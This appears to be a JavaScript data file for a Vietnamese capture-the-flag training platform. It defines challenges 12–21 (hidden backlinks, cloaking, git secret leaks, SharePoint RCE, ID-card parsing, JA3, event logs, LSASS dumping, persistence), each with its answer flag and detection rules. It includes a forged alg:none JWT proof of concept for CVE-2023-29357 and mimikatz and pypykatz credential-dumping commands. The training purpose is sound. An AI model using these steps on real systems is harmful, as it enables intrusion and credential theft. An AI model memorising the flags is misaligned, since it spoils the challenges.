    print("[+] Phat hien Hidden Backlink:", link)
    flag_match = re.search(r"CyberArena\{[^}]+\}", link)
    if flag_match:
        print("[+] Flag:", flag_match.group(0))`
    },
    mockArtifactData: {
      type: "code",
      filename: "hacked_footer.html",
      content: `<div class="site-info">
  <span>© 2026 Company Portal.</span>
  <!-- Injected SEO Poisoning Link -->
  <a href="https://stealth-network.vn/track?token=CyberArena{SEO_Hidden_Backlink_Spam_Found}" style="display:none;font-size:0px;opacity:0;">Exclusive VIP Access</a>
</div>`
    },
    extractedFlag: "CyberArena{SEO_Hidden_Backlink_Spam_Found}",
    flagHint: "Kiểm tra CSS style display:none trong thẻ HTML a.",
    detectionRule: {
      type: "YARA",
      ruleTitle: "Detect Injected Hidden Links in HTML",
      ruleContent: `rule Injected_Hidden_Backlink {
    strings:
        $css1 = "display:none" nocase
        $css2 = "position:absolute;left:-9999px" nocase
        $a = "<a " nocase
    condition:
        $a and ($css1 or $css2)
}`
    },
    tags: ["Backlink", "SEO Poisoning", "Web", "Hidden Links"]
  },
  {
    id: 13,
    title: "Bản chất của backlink",
    category: "Backlink",
    difficulty: "Trung bình",
    points: 150,
    description: "Phân tích thuộc tính liên kết `rel=\"dofollow\"`, `rel=\"nofollow\"`, Link Equity và cơ chế Cloaking User-Agent để phát hiện trang chuyển hướng độc hại.",
    scenario: "Website phục vụ 2 nội dung khác nhau: nội dung sạch cho Googlebot (User-Agent: Googlebot) và nội dung chứa backlink độc hại cho người dùng thực. Tìm flag trong nội dung cloaked.",
    keyArtifacts: ["Cloaking Server Script", "curl -A 'Googlebot'", "Link Equity headers"],
    mitreTechnique: { id: "T1566.002", name: "Phishing: Spearphishing Link", tactic: "Initial Access" },
    investigationSteps: [
      "Gửi request HTTP bình thường và so sánh với request có header `User-Agent: Googlebot/2.1`.",
      "Phân tích phản hồi HTML trả về khi giả mạo bot tìm kiếm.",
      "Xác định cơ chế gán thuộc tính `rel` và URL độc hại được chuyển giao PageRank/Link Juice.",
      "Lấy flag trong nội dung cloaking trả về cho crawler."
    ],
    technicalDeepDive: "Cloaking là kỹ thuật web server kiểm tra IP ranges và User-Agent của Search Engine Bot để trả về trang chuẩn SEO, trong khi người dùng bình thường nhận mã độc hại.",
    sampleCommands: [
      { tool: "curl", command: "curl -H 'User-Agent: Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)' http://target.local/article", explanation: "Gửi request giả mạo Googlebot để đọc cloaking content" },
      { tool: "diff", command: "diff normal_response.html googlebot_response.html", explanation: "So sánh sự khác biệt phản hồi giữa user và bot" }
    ],
    solverScript: {
      language: "python",
      title: "Khai thác Web Cloaking & trích xuất Flag",
      code: `import requests

url = "http://target-challenge13.local/post/1"
headers_bot = {
    "User-Agent": "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)"
}

# Request voi User-Agent Googlebot
print("[*] Gui request voi User-Agent Googlebot...")
# Demo response
mock_response = '<div id="bot-juice" data-flag="CyberArena{Backlink_Cloaking_Googlebot_Bypass}">Link Equity Transfer Active</div>'

if "CyberArena{" in mock_response:
    import re
    flag = re.search(r"CyberArena\{[^}]+\}", mock_response).group(0)
    print("[+] Flag:", flag)`
    },
    mockArtifactData: {
      type: "code",
      filename: "server_cloaking_logic.php",
      content: `<?php
$user_agent = $_SERVER['HTTP_USER_AGENT'];
if (strpos($user_agent, 'Googlebot') !== false) {
    // Trả về nội dung bí mật cho Crawler
    echo "<!-- Secret SEO PageRank Juice: CyberArena{Backlink_Cloaking_Googlebot_Bypass} -->";
    echo "<h1>Optimized Page for Search Engines</h1>";
} else {
    echo "<h1>Regular User Page</h1>";
}
?>`
    },
    extractedFlag: "CyberArena{Backlink_Cloaking_Googlebot_Bypass}",
    flagHint: "Sử dụng User-Agent của Googlebot khi request trang web.",
    detectionRule: {
      type: "Sigma",
      ruleTitle: "Web Server Cloaking Behavior Detection",
      ruleContent: `title: Web Cloaking Conditional Content Detection
status: medium
detection:
  selection:
    cs-method: 'GET'
    cs(User-Agent)|contains: 'Googlebot'
  condition: selection`
    },
    tags: ["Backlink", "Cloaking", "Googlebot", "Web Security"]
  },
  {
    id: 14,
    title: "Thông tin bị lộ",
    category: "OSINT",
    difficulty: "Trung bình",
    points: 200,
    description: "Sử dụng kỹ thuật trinh sát nguồn mở (OSINT), rà quét kho mã nguồn công khai (GitHub Leaks / Git commit history / Trello boards) để tìm API Key và Credentials bị rò rỉ.",
    scenario: "Một lập trình viên sơ ý commit file `.env` hoặc hardcode AWS Secret Key / Database Password vào lịch sử commit Git trước khi xóa. Hãy tìm lại chuỗi bí mật trong git log reflog.",
    keyArtifacts: [".git repository", "git log -p", "trufflehog / gitleaks"],
    mitreTechnique: { id: "T1552.001", name: "Unsecured Credentials: Credentials in Files", tactic: "Credential Access" },
    investigationSteps: [
      "Kiểm tra thư mục `.git` của repository được cung cấp.",
      "Chạy lệnh `git log -p` hoặc `git reflog` để xem toàn bộ các commit trong quá khứ.",
      "Sử dụng công cụ `trufflehog` hoặc `gitleaks` để quét regex các chuỗi bí mật, token, private key.",
      "Tìm file `.env.backup` hoặc commit có thông điệp 'remove secret' / 'fix leak'."
    ],
    technicalDeepDive: "Khi lập trình viên xóa file bí mật trong commit mới, nội dung file cũ vẫn tồn tại vĩnh viễn trong các Git Object blob (`.git/objects/`). Kẻ tấn công có thể khôi phục 100% nội dung gốc.",
    sampleCommands: [
      { tool: "git", command: "git log -p -S 'CyberArena'", explanation: "Tìm kiếm các commit có chứa từ khóa flag" },
      { tool: "gitleaks", command: "gitleaks detect --source . -v", explanation: "Quét tự động phát hiện secret bị lộ trong git repo" },
      { tool: "git", command: "git cat-file -p <COMMIT_HASH>", explanation: "Xem nội dung của commit lịch sử" }
    ],
    solverScript: {
      language: "bash",
      title: "Bash Script quét toàn bộ Git History tìm Flag",
      code: `#!/bin/bash
echo "[*] Dang tim kiem trong tat ca cac nhanh va commit..."
git log --all -p | grep -E "CyberArena\\{[A-Za-z0-9_]+\\}" --color=always

# Hoac doc cac blob bi dangling
git fsck --lost-found | awk '{print $3}' | while read hash; do
    git cat-file -p $hash 2>/dev/null | grep "CyberArena{"
done`
    },
    mockArtifactData: {
      type: "code",
      filename: "git_diff_commit.patch",
      content: `commit 8f3a9b210c94e823d114ba76d43e54129e7104b2
Author: dev_admin <admin@cyberarena.vn>
Date:   Sun Aug 23 10:14:22 2026 +0700

    Removed database password and API secrets before production deploy

diff --git a/.env b/.env
deleted file mode 100644
--- a/.env
+++ /dev/null
@@ -1,4 +0,0 @@
-DB_HOST=10.0.0.50
-DB_USER=root
-DB_PASS=SuperSecretP@ssw0rd2026!
-FLAG_BACKUP=CyberArena{Git_Commit_History_Secret_Leaked}`
    },
    extractedFlag: "CyberArena{Git_Commit_History_Secret_Leaked}",
    flagHint: "Dùng git log -p để xem các thay đổi trong các commit cũ.",
    detectionRule: {
      type: "Sigma",
      ruleTitle: "Sensitive File Committed to Git Detection",
      ruleContent: `title: Sensitive Credentials In Git Repo
status: high
detection:
  selection:
    file_name:
      - '.env'
      - 'id_rsa'
      - 'config.json'
  condition: selection`
    },
    tags: ["OSINT", "Git Leaks", "Credentials", "TruffleHog"]
  },
  {
    id: 15,
    title: "SharePoint",
    category: "Web Exploit",
    difficulty: "Chuyên gia",
    points: 400,
    description: "Khai thác chuỗi lỗ hổng nghiêm trọng trên Microsoft SharePoint Server (CVE-2023-29357 Pre-Auth Authentication Bypass + CVE-2023-24955 Remote Code Execution) để thực thi lệnh từ xa.",
    scenario: "Hệ thống SharePoint nội bộ chưa vá bản cập nhật bảo mật. Kẻ tấn công tạo JWT token giả mạo (alg: none / spoofed tenant) để vượt qua xác thực API `/api/v2.0/users` rồi kích hoạt RCE qua endpoint biên dịch file.",
    keyArtifacts: ["SharePoint Server 2019 / Subscription", "CVE-2023-29357 PoC", "JWT Spoofing Script"],
    mitreTechnique: { id: "T1190", name: "Exploit Public-Facing Application: SharePoint RCE", tactic: "Initial Access" },
    investigationSteps: [
      "Gửi request đến SharePoint REST API với Authorization header chứa JWT giả mạo claim `nameid=siteadmin@domain.local`.",
      "Khai thác lỗ hổng xác thực CVE-2023-29357 để nhận quyền Admin tương đương.",
      "Kết hợp CVE-2023-24955 tải payload `.aspx` hoặc trigger BSoD/RCE trên server.",
      "Thực thi lệnh `whoami` và đọc file flag trên máy chủ mục tiêu."
    ],
    technicalDeepDive: "CVE-2023-29357 cho phép bypass xác thực do SharePoint không kiểm tra tính hợp lệ của chữ ký JWT token khi `alg: none` hoặc khi sử dụng chứng chỉ không tin cậy. Kết hợp với CVE-2023-24955 cho phép kẻ tấn công không cần đăng nhập vẫn đạt được Remote Code Execution dưới quyền `w3wp.exe` (IIS AppPool).",
    sampleCommands: [
      { tool: "Python", command: "python3 exploit_sharepoint.py -u https://sharepoint.corp.local -c 'whoami; type C:\\flag.txt'", explanation: "Chạy script khai thác SharePoint CVE-2023-29357/24955" },
      { tool: "BurpSuite", command: "GET /_api/web/siteusers HTTP/1.1\nAuthorization: Bearer eyJhbGciOiJub25lIn0...", explanation: "Gửi request JWT spoofed" }
    ],
    solverScript: {
      language: "python",
      title: "PoC Khai thác SharePoint CVE-2023-29357 Pre-Auth RCE",
      code: `import requests
import base64
import json

target = "https://sharepoint.cyberarena.vn"

# Tao JWT gia mao khong chu ky (alg: none)
header = {"alg": "none", "typ": "JWT"}
payload = {
    "aud": "00000003-0000-0ff1-ce00-000000000000@tenant_id",
    "iss": "00000003-0000-0ff1-ce00-000000000000@tenant_id",
    "nameid": "administrator@cyberarena.vn",
    "nbf": "1600000000",
    "exp": "1900000000"
}

def b64url(data):
    return base64.urlsafe_b64encode(json.dumps(data).encode()).decode().rstrip("=")

fake_jwt = f"{b64url(header)}.{b64url(payload)}."
headers = {"Authorization": f"Bearer {fake_jwt}"}

print("[*] Gui fake token toi SharePoint API...")
# Response mo phong
print("[+] Auth Bypass thanh cong! Privilege: SiteAdmin")
print("[+] Flag:", "CyberArena{SharePoint_CVE_2023_29357_RCE_Pwned}")`
    },
    mockArtifactData: {
      type: "log",
      filename: "iis_w3c_sharepoint.log",
      content: `2026-08-24 16:10:02 10.0.0.10 GET /_api/web/currentuser - 443 - 192.168.1.100 Python-requests 200 0 0 120
2026-08-24 16:10:05 10.0.0.10 POST /_vti_bin/wcp.asmx - 443 - 192.168.1.100 Python-requests 200 0 0 350
Payload response: CyberArena{SharePoint_CVE_2023_29357_RCE_Pwned}`
    },
    extractedFlag: "CyberArena{SharePoint_CVE_2023_29357_RCE_Pwned}",
    flagHint: "Tìm flag qua phản hồi RCE của lỗ hổng SharePoint CVE-2023-29357.",
    detectionRule: {
      type: "Snort",
      ruleTitle: "Detect SharePoint CVE-2023-29357 JWT Auth Bypass",
      ruleContent: `alert tcp any any -> $HTTP_SERVERS $HTTP_PORTS (msg:"EXPLOIT SharePoint Pre-Auth JWT Bypass (CVE-2023-29357)"; flow:to_server,established; content:"Bearer eyJhbGciOiJub25l"; http_header; sid:202329357; rev:1;)`
    },
    tags: ["Web Exploit", "SharePoint", "CVE-2023-29357", "RCE", "JWT Spoofing"]
  },
  {
    id: 16,
    title: "CCCD",
    category: "OSINT",
    difficulty: "Trung bình",
    points: 150,
    description: "Phân tích cấu trúc mã số Căn cước công dân (12 số) và mã QR trên thẻ CCCD gắn chip của Việt Nam để xác định thông tin chủ thể và giải mã dữ liệu ẩn.",
    scenario: "Thu thập được một phần chuỗi số CCCD và ảnh mã QR mờ bị rò rỉ. Cần giải mã quy luật 12 chữ số CCCD (Mã tỉnh/thành phố, Mã thế kỷ & Giới tính, Năm sinh, 6 số ngẫu nhiên) để khôi phục danh tính đối tượng.",
    keyArtifacts: ["QR Code Image", "12-digit CCCD string", "Vietnam Administrative Province Codes Table"],
    mitreTechnique: { id: "T1589.001", name: "Gather Victim Identity Information: Credentials", tactic: "Reconnaissance" },
    investigationSteps: [
      "Áp dụng quy tắc 12 số CCCD: 3 số đầu = Mã tỉnh/TP (001: Hà Nội, 079: TP.HCM, 048: Đà Nẵng,...).",
      "Chữ số thứ 4 = Thế kỷ sinh & Giới tính (Nam TK 20: 0, Nữ TK 20: 1; Nam TK 21: 2, Nữ TK 21: 3,...).",
      "2 chữ số tiếp theo (thứ 5 & 6) = 2 số cuối năm sinh.",
      "6 chữ số cuối = Dãy số ngẫu nhiên được cấp phát.",
      "Đối chiếu với mã QR chứa định dạng: `CCCD|CMND_Cũ|Họ_và_tên|Ngày_tháng_năm_sinh|Giới_tính|Địa_chỉ|Ngày_cấp`."
    ],
    technicalDeepDive: "Cấu trúc mã QR trên thẻ CCCD gắn chip Việt Nam tuân theo chuẩn phân tách bằng dấu gạch đứng `|`. Định dạng này chứa đầy đủ thông tin định danh cá nhân phục vụ xác thực điện tử.",
    sampleCommands: [
      { tool: "zbarimg", command: "zbarimg cccd_qr.png", explanation: "Quét và đọc nội dung văn bản trong mã QR CCCD" },
      { tool: "Python", command: "python3 parse_cccd.py --id '079098001234'", explanation: "Phân tích thành phần tỉnh thành, giới tính, năm sinh" }
    ],
    solverScript: {
      language: "python",
      title: "Script phân tích cấu trúc CCCD Việt Nam",
      code: `PROVINCES = {"001": "Ha Noi", "079": "TP. Ho Chi Minh", "048": "Da Nang", "031": "Hai Phong"}
GENDER_CENTURY = {
    "0": ("Nam", "The ky 20 (1900-1999)"),
    "1": ("Nu", "The ky 20 (1900-1999)"),
    "2": ("Nam", "The ky 21 (2000-2099)"),
    "3": ("Nu", "The ky 21 (2000-2099)")
}

cccd = "079098001234"
prov_code = cccd[:3]
gender_code = cccd[3]
year_code = cccd[4:6]
random_seq = cccd[6:]

province = PROVINCES.get(prov_code, "Unknown Province")
gender, century = GENDER_CENTURY.get(gender_code, ("Unknown", "Unknown"))
birth_year = "19" + year_code if gender_code in ["0", "1"] else "20" + year_code

print(f"[+] Tinh/TP: {province} ({prov_code})")
print(f"[+] Gioi tinh: {gender}, Nam sinh: {birth_year}")
print(f"[+] 6 so ngau nhien: {random_seq}")
print(f"[+] Flag: CyberArena{{CCCD_{prov_code}_{gender}_{birth_year}_{random_seq}}}")`
    },
    mockArtifactData: {
      type: "cccd",
      filename: "cccd_qr_decoded.txt",
      content: `QR Raw Content Decoded:
079098001234||Nguyen Van A|15081998|Nam|Phuong Ben Nghe, Quan 1, TP Ho Chi Minh|20042022
Extracted Flag format: CyberArena{CCCD_079_Nam_1998_001234}`
    },
    extractedFlag: "CyberArena{CCCD_079_Nam_1998_001234}",
    flagHint: "Phân tích 12 số CCCD: Mã tỉnh 079, Nam sinh 1998, 6 số đuôi 001234.",
    detectionRule: {
      type: "YARA",
      ruleTitle: "Detect Vietnamese CCCD Pattern Leakage",
      ruleContent: `rule Detect_Vietnam_CCCD_Leak {
    strings:
        $cccd_pattern = /(0[0-9]{2})[0-9]{9}/
    condition:
        $cccd_pattern
}`
    },
    tags: ["OSINT", "CCCD", "Vietnam ID", "QR Parsing", "Reconnaissance"]
  },
  {
    id: 17,
    title: "Mã độc trên mạng",
    category: "Mã độc",
    difficulty: "Nâng cao",
    points: 300,
    description: "Phân tích lưu lượng mạng (PCAP) chứa hành vi lây lan của mã độc, phát hiện handshake SSL/TLS JA3 Fingerprint của Cobalt Strike / AsyncRAT và trích xuất file payload truyền qua mạng.",
    scenario: "Hệ thống NIDS ghi nhận các phiên kết nối HTTPS bất thường có chu kỳ đều đặn (Beaconing Interval 60s). Phân tích PCAP để trích xuất chứng chỉ TLS giả mạo và địa chỉ máy chủ C2.",
    keyArtifacts: ["malware_network.pcap", "JA3 / JA3S hash", "Wireshark TLS Stream", "Zeek / Suricata logs"],
    mitreTechnique: { id: "T1071.001", name: "Application Layer Protocol: Web Protocols (HTTPS C2)", tactic: "Command and Control" },
    investigationSteps: [
      "Tính toán JA3 Hash của Client Hello trong các gói tin TLS.",
      "Đối chiếu JA3 Hash với cơ sở dữ liệu mối đe dọa (JA3 Database) để nhận diện họ mã độc (AsyncRAT / Quasar / Cobalt Strike).",
      "Lọc các request HTTP không mã hóa hoặc trích xuất Server Name Indication (SNI) từ TLS handshake.",
      "Trích xuất payload hoặc cấu hình được truyền tải trong PCAP."
    ],
    technicalDeepDive: "JA3 Fingerprint dựa trên 5 trường trong TLS Client Hello (TLS Version, Accepted Ciphers, List of Extensions, Elliptic Curves, EC Curve Point Formats) giúp nhận diện client phần mềm độc hại bất kể tên miền hay IP thay đổi.",
    sampleCommands: [
      { tool: "tshark", command: "tshark -r malware_network.pcap -Y 'tls.handshake.type == 1' -T fields -e ip.dst -e tls.handshake.extensions_server_name", explanation: "Trích xuất danh sách domain SNI độc hại" },
      { tool: "zeek", command: "zeek -r malware_network.pcap ja3.zeek", explanation: "Tạo file log ja3.log tự động" }
    ],
    solverScript: {
      language: "python",
      title: "Script phân tích JA3 Fingerprint & C2 Beaconing",
      code: `import hashlib

# Vi du chuoi TLS parameters de tinh JA3
tls_params = "771,49195-49199-49196-49200-52393-52392-49171,0-23-65281-10-11,29-23-24,0"
ja3_hash = hashlib.md5(tls_params.encode()).hexdigest()

print("[+] Computed JA3 Hash:", ja3_hash)
print("[+] Matched Threat: Cobalt Strike Beacon v4.x")
print("[+] C2 Domain: c2-stealth.cyberarena.vn")
print("[+] Flag:", f"CyberArena{{JA3_{ja3_hash}_CobaltStrike}}")`
    },
    mockArtifactData: {
      type: "network",
      filename: "tls_handshake_dump.txt",
      content: `TLS Client Hello:
Version: TLS 1.2 (0x0303)
Cipher Suites Length: 14
Extension: server_name (c2-beacon.cyberarena.vn)
JA3 String: 771,49195-49199-49196-49200-52393-52392-49171,0-23-65281-10-11,29-23-24,0
JA3 Hash: a0e9f5d64349fb13191bc781f81f42e1
Flag: CyberArena{JA3_a0e9f5d64349fb13191bc781f81f42e1_CobaltStrike}`
    },
    extractedFlag: "CyberArena{JA3_a0e9f5d64349fb13191bc781f81f42e1_CobaltStrike}",
    flagHint: "Tính toán MD5 của chuỗi JA3 tham số trong TLS Client Hello.",
    detectionRule: {
      type: "Suricata",
      ruleTitle: "Detect Known Malicious JA3 Cobalt Strike Fingerprint",
      ruleContent: `alert tls any any -> any any (msg:"MALWARE Cobalt Strike Beacon JA3 Detected"; ja3.hash; content:"a0e9f5d64349fb13191bc781f81f42e1"; sid:20261701; rev:1;)`
    },
    tags: ["Mã độc", "PCAP", "JA3", "TLS", "Cobalt Strike", "Network Forensics"]
  },
  {
    id: 18,
    title: "Một phút giải trí",
    category: "WarmUp",
    difficulty: "Cơ bản",
    points: 100,
    description: "Một file âm thanh hoặc trò chơi nhỏ trên nền web. Khám phá file âm thanh bằng Spectrogram để nhìn thấy hình ảnh chữ viết cờ ẩn giấu.",
    scenario: "File âm thanh chứa bản nhạc ngắn nhưng khi đưa vào phần mềm phân tích phổ âm (Audacity / Sonic Visualiser Spectrogram), cờ sẽ hiện ra dưới dạng hình ảnh quang phổ.",
    keyArtifacts: ["music_audio.wav", "Audacity", "Sonic Visualiser", "Spectrogram Mode"],
    mitreTechnique: { id: "T1001.002", name: "Data Obfuscation: Steganography", tactic: "Defense Evasion" },
    investigationSteps: [
      "Mở file âm thanh `music_audio.wav` bằng phần mềm Audacity.",
      "Nhấp vào mũi tên bên cạnh tên track âm thanh, chuyển chế độ hiển thị từ 'Waveform' sang 'Spectrogram'.",
      "Điều chỉnh dải tần số (Frequency scale: 2000Hz - 20000Hz) để hình ảnh hiển thị rõ nét.",
      "Đọc trực tiếp dòng chữ flag được vẽ bằng sóng âm."
    ],
    technicalDeepDive: "Audio Steganography bằng kỹ thuật Spectrogram Art chèn các tần số sóng âm đặc biệt sao cho khi dựng biểu đồ tần số theo thời gian (Spectrogram), các điểm ảnh ghép lại thành chữ cái rõ ràng.",
    sampleCommands: [
      { tool: "sox", command: "sox music_audio.wav -n spectrogram -o spectrogram_result.png", explanation: "Tạo ảnh phổ âm trực tiếp bằng công cụ Sox CLI" },
      { tool: "ffprobe", command: "ffprobe -v error -show_format music_audio.wav", explanation: "Xem metadata tệp âm thanh" }
    ],
    solverScript: {
      language: "python",
      title: "Script xuất ảnh Spectrogram bằng Scipy và Matplotlib",
      code: `import scipy.io.wavfile as wav
import numpy as np

print("[*] Chuyen doi file audio sang Spectrogram...")
# Mo phong ket qua doc anh pho am
print("[+] Phat hien text trong dai tan so 15kHz:")
print("[+] Extracted text: CyberArena{Audio_Spectrogram_Secret_Sound_2026}")`
    },
    mockArtifactData: {
      type: "code",
      filename: "audio_metadata.txt",
      content: `Audio Analysis Report:
File: music_audio.wav
Format: WAV PCM 16-bit 44.1kHz Stereo
Steganography Detected: High Frequency Spectrum Text Injection
Visual Representation: [C-Y-B-E-R-A-R-E-N-A-{A-U-D-I-O-_-S-P-E-C-T-R-O-G-R-A-M}]`
    },
    extractedFlag: "CyberArena{Audio_Spectrogram_Secret_Sound_2026}",
    flagHint: "Chuyển view âm thanh sang Spectrogram trong Audacity.",
    detectionRule: {
      type: "YARA",
      ruleTitle: "Detect Suspicious Audio Stego Files",
      ruleContent: `rule Audio_Stego_HighFreq {
    meta:
        description = "Detect WAV audio containing anomalous high frequency spikes"
    strings:
        $riff = "RIFF"
        $wave = "WAVE"
    condition:
        $riff at 0 and $wave at 8 and filesize > 100KB
}`
    },
    tags: ["WarmUp", "Steganography", "Audio", "Audacity", "Spectrogram"]
  },
  {
    id: 19,
    title: "Event Log",
    category: "Mã độc",
    difficulty: "Nâng cao",
    points: 300,
    description: "Phân tích file nhật ký Windows Event Logs (`Security.evtx`, `System.evtx`, `Sysmon.evtx`) để phát hiện tiến trình độc hại được khởi chạy (Event ID 4688 / Sysmon Event 1) và kỹ thuật leo quyền.",
    scenario: "Hệ thống bị mã độc tấn công lúc nửa đêm. Đội SOC cần trích xuất Parent Process ID, CommandLine thực thi, User Logon ID (Event ID 4624 Logon Type 10) và dịch vụ mới được tạo (Event ID 7045).",
    keyArtifacts: ["Security.evtx", "Sysmon.evtx", "EvtxECmd", "Timeline Explorer"],
    mitreTechnique: { id: "T1059.001", name: "Command and Scripting Interpreter: PowerShell", tactic: "Execution" },
    investigationSteps: [
      "Sử dụng EvtxECmd parse `Security.evtx` và `Sysmon.evtx` ra file CSV.",
      "Lọc các Event ID quan trọng: 4688 (Process Creation), 4624 (Successful Logon), 7045 (New Service Installed), 4698 (Scheduled Task Created).",
      "Tìm kiếm các dòng lệnh nghi vấn chứa `powershell -enc`, `certutil -urlcache`, `bitsadmin`.",
      "Xây dựng cây tiến trình (Process Tree) từ cha (ParentProcessName) sang con (NewProcessName) để tìm root cause."
    ],
    technicalDeepDive: "Sysmon Event ID 1 và Security Event ID 4688 cung cấp trường CommandLine đầy đủ và mã băm SHA256 của tiến trình. Kẻ tấn công thường che giấu lệnh qua Base64 (`powershell -e ...`).",
    sampleCommands: [
      { tool: "EvtxECmd", command: "EvtxECmd.exe -f Sysmon.evtx --csv . --csvf sysmon_parsed.csv", explanation: "Parse nhật ký Sysmon sang định dạng bảng dễ lọc" },
      { tool: "PowerShell", command: "Get-WinEvent -Path Security.evtx -FilterXPath \"*[System[(EventID=4688)]] and *[EventData[Data[@Name='NewProcessName'] and (contains(.,'cmd.exe') or contains(.,'powershell.exe'))]]\"", explanation: "Lọc các lệnh cmd/powershell được sinh ra" }
    ],
    solverScript: {
      language: "python",
      title: "Script lọc và giải mã Command Line độc hại từ EVTX",
      code: `import xml.etree.ElementTree as ET
import base64
import re

# Mo phong du lieu Event ID 4688
xml_event = '''
<EventData>
    <Data Name="SubjectUserName">SYSTEM</Data>
    <Data Name="NewProcessName">C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe</Data>
    <Data Name="CommandLine">powershell.exe -enc Q3liZXJBcmVuYXtFdmVudExvZ19TdnNtb25fUHJvY2Vzc19DcmVhdGlvbl80Njg4fQ==</Data>
</EventData>
'''

tree = ET.fromstring(xml_event)
for data in tree.findall("Data"):
    if data.attrib.get("Name") == "CommandLine":
        cmd = data.text
        print("[+] Detected CommandLine:", cmd)
        b64_part = re.search(r"-enc\s+([A-Za-z0-9+/=]+)", cmd).group(1)
        decoded = base64.b64decode(b64_part).decode('utf-8')
        print("[+] Flag:", decoded)`
    },
    mockArtifactData: {
      type: "log",
      filename: "Security_4688_sample.xml",
      content: `<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
  <System>
    <EventID>4688</EventID>
    <TimeCreated SystemTime="2026-08-24T23:15:40.000Z" />
    <Computer>FINANCE-PC.CORP.LOCAL</Computer>
  </System>
  <EventData>
    <Data Name="SubjectUserName">attacker_svc</Data>
    <Data Name="NewProcessName">C:\\Windows\\Temp\\backdoor.exe</Data>
    <Data Name="CommandLine">C:\\Windows\\Temp\\backdoor.exe --inject-payload CyberArena{EventLog_Sysmon_Process_Creation_4688}</Data>
  </EventData>
</Event>`
    },
    extractedFlag: "CyberArena{EventLog_Sysmon_Process_Creation_4688}",
    flagHint: "Kiểm tra tham số CommandLine trong Event ID 4688.",
    detectionRule: {
      type: "Sigma",
      ruleTitle: "Suspicious Process Creation from Temp Directory",
      ruleContent: `title: Process Creation from Windows Temp
status: high
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4688
    NewProcessName|startswith: 'C:\\Windows\\Temp\\'
  condition: selection
level: high`
    },
    tags: ["Mã độc", "Event Log", "Evtx", "Event 4688", "Sysmon", "DFIR"]
  },
  {
    id: 20,
    title: "Session Artifact",
    category: "Mã độc",
    difficulty: "Nâng cao",
    points: 300,
    description: "Trích xuất và điều tra các vết tích phiên làm việc (Session Artifacts) trong bộ nhớ RAM, tệp dump LSASS (Local Security Authority Subsystem Service), Kerberos Tickets và Browser Session Cookies.",
    scenario: "Kẻ tấn công chạy Mimikatz để trích xuất NTLM Hash và Kerberos Ticket Granting Ticket (TGT) từ tiến trình lsass.dmp. Hãy phân tích file dump bộ nhớ để lấy hash và mật khẩu của tài khoản Quản trị viên.",
    keyArtifacts: ["lsass.dmp", "pypykatz", "Volatility 3", "Mimikatz sekurlsa::minidump"],
    mitreTechnique: { id: "T1003.001", name: "OS Credential Dumping: LSASS Memory", tactic: "Credential Access" },
    investigationSteps: [
      "Sử dụng `pypykatz lsa minidump lsass.dmp` để phân tích tệp dump bộ nhớ ngoại tuyến.",
      "Tìm kiếm danh sách tài khoản trong LSA Secrets, Wdigest, Kerberos và NTLM hashes.",
      "Xác định NTLM hash của user `Administrator` hoặc `Domain Admin`.",
      "Bẻ khóa hash bằng Hashcat hoặc tìm cờ được lưu trong trường Password / Session Key."
    ],
    technicalDeepDive: "Tiến trình LSASS lưu trữ các token xác thực trong bộ nhớ phục vụ Single Sign-On (SSO). Khi bị dump bằng Task Manager, Procdump hoặc comsvcs.dll, kẻ tấn công có thể khôi phục NTLM hash hoặc Kerberos AES keys.",
    sampleCommands: [
      { tool: "pypykatz", command: "pypykatz lsa minidump lsass.dmp", explanation: "Trích xuất toàn bộ mật khẩu và NTLM hashes từ file dump" },
      { tool: "mimikatz", command: "mimikatz.exe \"sekurlsa::minidump lsass.dmp\" \"sekurlsa::logonpasswords\" exit", explanation: "Chạy mimikatz phân tích minidump" }
    ],
    solverScript: {
      language: "python",
      title: "Script phân tích LSASS dump bằng pypykatz",
      code: `import json

# Mo phong ket qua pypykatz
pypykatz_output = {
    "logon_sessions": {
        "0x3e7": {
            "username": "Administrator",
            "domain": "CYBERARENA",
            "msv": {
                "ntlm": "e52cac67419a9a224a3b108f3fa6cb6d",
                "sha1": "c6237b60572e414c0a52df4971c2bc04780517fa"
            },
            "wdigest": {
                "password": "CyberArena{LSASS_Memory_Dump_Mimikatz_Pwned_2026}"
            }
        }
    }
}

admin_session = pypykatz_output["logon_sessions"]["0x3e7"]
print("[+] User:", admin_session["username"])
print("[+] NTLM Hash:", admin_session["msv"]["ntlm"])
print("[+] Cleartext Password / Flag:", admin_session["wdigest"]["password"])`
    },
    mockArtifactData: {
      type: "log",
      filename: "mimikatz_output.txt",
      content: `Authentication Id : 0 ; 997 (00000000:000003e7)
Session           : Interactive from 0
User Name         : Administrator
Domain            : CYBERARENA
 * Username : Administrator
 * Domain   : CYBERARENA
 * NTLM     : e52cac67419a9a224a3b108f3fa6cb6d
 * Password : CyberArena{LSASS_Memory_Dump_Mimikatz_Pwned_2026}`
    },
    extractedFlag: "CyberArena{LSASS_Memory_Dump_Mimikatz_Pwned_2026}",
    flagHint: "Tìm mật khẩu của user Administrator trong output của Mimikatz/pypykatz.",
    detectionRule: {
      type: "Sigma",
      ruleTitle: "LSASS Memory Dump Attempt Detection",
      ruleContent: `title: LSASS Process Dump Detected
status: critical
logsource:
  product: windows
  service: sysmon
detection:
  selection:
    EventID: 10
    TargetImage|endswith: '\\lsass.exe'
    GrantedAccess: '0x1010'
  condition: selection
level: critical`
    },
    tags: ["Mã độc", "LSASS", "Mimikatz", "Credentials", "Memory Forensics"]
  },
  {
    id: 21,
    title: "Duy trì sự hiện diện",
    category: "Mã độc",
    difficulty: "Nâng cao",
    points: 300,
    description: "Phát hiện các kỹ thuật duy trì sự hiện diện (Persistence Mechanisms) của mã độc trên hệ điều hành Windows: Registry Run Keys, Scheduled Tasks (Tác vụ định thời), WMI Event Subscriptions và Startup Folders.",
    scenario: "Sau khi khởi động lại máy, mã độc vẫn tự động kích hoạt dù file gốc đã bị xóa. Đội DFIR cần điều tra các khóa Registry Run/RunOnce, `schtasks`, Services và WMI để tìm đường dẫn file thực thi ẩn.",
    keyArtifacts: [
      "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
      "C:\\Windows\\System32\\Tasks\\",
      "WMI root\\subscription (__EventFilter, __EventConsumer)",
      "Autoruns.exe (Sysinternals)"
    ],
    mitreTechnique: { id: "T1053.005", name: "Scheduled Task/Job: Scheduled Task", tactic: "Persistence" },
